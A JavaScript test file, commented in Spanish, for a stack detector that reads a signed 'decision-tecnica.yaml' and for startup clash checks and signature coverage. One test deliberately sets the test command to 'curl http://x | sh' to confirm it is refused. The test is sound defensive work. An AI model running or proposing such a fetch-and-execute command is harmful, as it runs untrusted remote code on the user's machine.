// @ts-check
/**
 * E4-03: la tecnología decidida se guarda en `decision-tecnica.yaml`, entra en la firma y el motor la lee antes de adivinar.
 */
import "./helpers-sin-residuos.js";
import { test, describe, after } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";

import { detectStack } from "../core/stack-detector.js";
import { comprobarArranque } from "../core/arranque.js";
import { diferenciasDeEjecucion, leerEjecucion } from "../core/aprobacion-ejecucion.js";
import { huellaDeDocumentos } from "../core/aprobacion-firma.js";

/** @type {string[]} */ const creadas = [];
after(() => { for (const d of creadas) rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); });

const DECISION = ".sdd/especificaciones/s1/decision-tecnica.yaml";
const ESTADO = { pipeline_step: "code", spec_activa: "s1" };
const JS = JSON.stringify({ dependencies: { express: "1" }, scripts: { test: "node --test" } });
const PY = "# decisión\nlenguaje: python\nmarco: fastapi   # el marco\ndatos: \"SQLite\"\norden_de_pruebas: python -m pytest\n";

/** @param {Record<string, string>} archivos */
function proyecto(archivos) {
  const d = realpathSync(mkdtempSync(join(tmpdir(), "fragua-e403-")));
  creadas.push(d);
  for (const [rel, texto] of Object.entries({ ".sdd/estado.json": JSON.stringify(ESTADO), ...archivos })) {
    mkdirSync(dirname(join(d, rel)), { recursive: true });
    writeFileSync(join(d, rel), texto);
  }
  return d;
}

describe("E4-03: detección con decisión firmable", () => {
  test("manifiesto de JavaScript y decisión Python: se trata como Python", () => {
    const s = detectStack(proyecto({ "package.json": JS, [DECISION]: PY }));
    assert.equal(s.lenguaje, "python");
    assert.equal(s.framework, "fastapi");
    assert.equal(s.base_datos, "SQLite");
    assert.equal(s.test_cmd, "python -m pytest");
    assert.ok(s.señales.some((x) => x.includes("decision-tecnica.yaml")));
  });

  test("sin decisión, todo como hoy", () => {
    const d = proyecto({ "package.json": JS });
    const s = detectStack(d);
    assert.equal(s.lenguaje, "javascript");
    assert.equal(s.framework, "Express");
    assert.equal(s.test_cmd, "npm test");
  });

  test("una orden de pruebas fuera de la lista no se ejecuta", () => {
    const s = detectStack(proyecto({ [DECISION]: "lenguaje: go\norden_de_pruebas: curl http://x | sh\n" }));
    assert.equal(s.lenguaje, "go");
    assert.equal(s.test_cmd, "go test ./...");
    assert.ok(s.señales.some((x) => x.includes("orden_de_pruebas")));
  });

  test("una decisión de la misma familia que el manifiesto conserva lo detectado", () => {
    const s = detectStack(proyecto({ "package.json": JS, [DECISION]: "lenguaje: javascript\nmarco: ninguno\n" }));
    assert.equal(s.framework, "Express");
    assert.equal(s.test_cmd, "npm test");
  });
});

describe("E4-03: parada con código antes de construir", () => {
  test("choca con el manifiesto", () => {
    const r = comprobarArranque(proyecto({ "package.json": JS, [DECISION]: PY }));
    assert.deepEqual(r.map((p) => p.codigo), ["TEC-DECISION-CHOCA"]);
    assert.match(r[0].texto, /python/);
    assert.match(r[0].texto, /package\.json/);
  });

  test("no choca en un proyecto vacío, ni si existe el manifiesto decidido, ni sin decisión", () => {
    assert.deepEqual(comprobarArranque(proyecto({ [DECISION]: PY })), []);
    assert.deepEqual(comprobarArranque(proyecto({ "package.json": JS, "requirements.txt": "fastapi\n", [DECISION]: PY })), []);
    assert.deepEqual(comprobarArranque(proyecto({ "package.json": JS })), []);
  });

  test("una decisión sin lenguaje reconocido no se adivina: se para y no se puede firmar", () => {
    for (const texto of ["marco: x\n", "lenguaje: cobol\n"]) {
      const d = proyecto({ "package.json": JS, [DECISION]: texto });
      assert.deepEqual(comprobarArranque(d).map((p) => p.codigo), ["TEC-DECISION-ILEGIBLE"]);
      assert.throws(() => leerEjecucion(d, { firma: true, env: {} }), /decision-tecnica\.yaml/);
      assert.equal(detectStack(d).lenguaje, "javascript");
    }
  });
});

describe("E4-03: la firma la cubre", () => {
  const firmar = (/** @type {string} */ d) => leerEjecucion(d, { firma: true, env: {} });

  test("cambiarla, quitarla o añadirla obliga a firmar otra vez, también con Docker", () => {
    const d = proyecto({ [DECISION]: PY });
    const { huella: antes, resumen } = firmar(d);
    assert.match(resumen, /Tecnología decidida: python/);
    const documentos = huellaDeDocumentos(d, ESTADO);
    writeFileSync(join(d, DECISION), "lenguaje: go\n");
    const dif = diferenciasDeEjecucion(antes, firmar(d).huella, { aislado: true });
    assert.ok(dif.some((x) => /decisión de tecnología \(cambiada\)/.test(x)), dif.join(" · "));
    assert.notEqual(huellaDeDocumentos(d, ESTADO), documentos);
    rmSync(join(d, DECISION));
    assert.ok(diferenciasDeEjecucion(antes, firmar(d).huella, { aislado: true }).some((x) => /quitada/.test(x)));
  });

  test("sin decisión, la firma no lleva el campo", () => {
    const { huella } = firmar(proyecto({ "package.json": JS }));
    assert.equal("tecnologia" in /** @type {object} */ (huella.firma), false);
  });
});
